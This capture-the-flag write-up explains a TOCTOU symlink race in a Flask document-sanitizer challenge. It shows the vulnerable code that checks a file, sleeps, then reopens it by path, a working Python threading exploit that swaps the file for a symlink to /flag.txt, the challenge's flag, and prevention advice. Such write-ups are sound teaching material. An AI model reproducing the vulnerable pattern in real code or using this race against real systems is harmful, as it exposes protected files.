# With Open Arms

| | |
|---|---|
| **Category** | Web |
| **Difficulty** | Easy |
| **Author** | Chthonic Cream |
| **Phase** | Wave 2 |

**Challenge Description:**

> Welcome to SanitizeVault!
>
> Before any sensitive document is distributed to the executive board, it passes through our Python-powered safety sanitizer. Our security engineers proudly use Python's standard `with open()` context manager to inspect files before release.
>
> Can you bypass the inspection and read the confidential flag?

---

- **Category:** Web
- **Difficulty:** Easy
- **Author:** Chthonic Cream
- **Flag:** `GCTF26{w1th_0p3n_arms_t0ct0u_syml1nk_pwn}`

---

## Challenge Summary

The application is **SanitizeVault**, a document sanitization portal written in Python (Flask).

Users can:

1. Create new text files in their isolated session workspace (`POST /api/create`).
2. Create symbolic links / aliases in their workspace (`POST /api/shortcut`).
3. Submit a document for security auditing and release (`POST /api/audit`).

When auditing a document (`/api/audit`), the server inspects the file using Python's `with open()` statement to ensure it does not contain the flag string (`GCTF26`) or sensitive keywords. If approved, it releases the file content.

---

## Vulnerability Analysis

Looking at `/api/audit` in `app.py`:

```python
# PHASE 1: Time of Check (TOC)
with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
    checked_content = f.read()
    if "gctf26" in checked_content.lower() or "flag" in checked_content.lower():
        return jsonify({"error": "Security Alert: Sensitive content detected!"}), 403

# PHASE 2: Inspection Delay (Heuristic Threat Scan)
time.sleep(0.5)

# PHASE 3: Time of Use (TOU)
with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
    released_content = f.read()

return jsonify({"status": "approved", "content": released_content})
```

Notice the critical flaw:

1. **Time of Check (TOC):** The server opens `filepath` by path to read and check its content.
2. **Artificial Delay:** The server sleeps for 500ms simulating an antivirus / threat scan.
3. **Time of Use (TOU):** The server opens `filepath` **again by path** using `with open()` to return the content to the user, rather than reusing the already-inspected buffer or retaining an open file descriptor.

Because the file is opened by its string path twice with a 500ms delay in between, this creates a classic **Time-of-Check to Time-of-Use (TOCTOU)** race condition.

---

## Exploitation

If we create a symlink directly to `/flag.txt` before calling `/api/audit`, Phase 1 opens `/flag.txt`, detects the `GCTF26` flag prefix, and rejects the request with a `403 Forbidden`.

To bypass the check:

1. Create a regular harmless file: `POST /api/create` with `{"filename": "doc.txt", "content": "harmless text"}`.
2. Trigger the audit: `POST /api/audit` with `{"filename": "doc.txt"}`.
3. While Phase 2 (`time.sleep(0.5)`) is sleeping, immediately send a request to replace `doc.txt` with a symlink to `/flag.txt`:
   `POST /api/shortcut` with `{"filename": "doc.txt", "target": "/flag.txt"}`.
4. When Phase 3 executes, `with open("doc.txt", "r")` follows the newly created symlink to `/flag.txt` and returns the flag!

---

## Exploit Script

```python
import sys
import threading
import time
import requests

def exploit(url):
    s = requests.Session()
    filename = "doc.txt"

    # 1. Create harmless file
    s.post(f"{url}/api/create", json={"filename": filename, "content": "safe"})

    # 2. Race condition
    def audit():
        r = s.post(f"{url}/api/audit", json={"filename": filename})
        print(r.json())

    def swap():
        time.sleep(0.12)
        s.post(f"{url}/api/shortcut", json={"filename": filename, "target": "/flag.txt"})

    t1 = threading.Thread(target=audit)
    t2 = threading.Thread(target=swap)
    t1.start(); t2.start()
    t1.join(); t2.join()

if __name__ == "__main__":
    exploit(sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000")
```

---

## Prevention

1. **Don't re-open by path:** Once the file content is validated in memory, return or process the in-memory string directly rather than re-reading the filesystem path.
2. **Use File Descriptors & `O_NOFOLLOW`:** If re-reading is necessary, use `os.open(filepath, os.O_RDONLY | os.O_NOFOLLOW)` and operate on the file descriptor (`os.fdopen`), or check `os.fstat(fd)` to ensure the underlying inode has not changed.
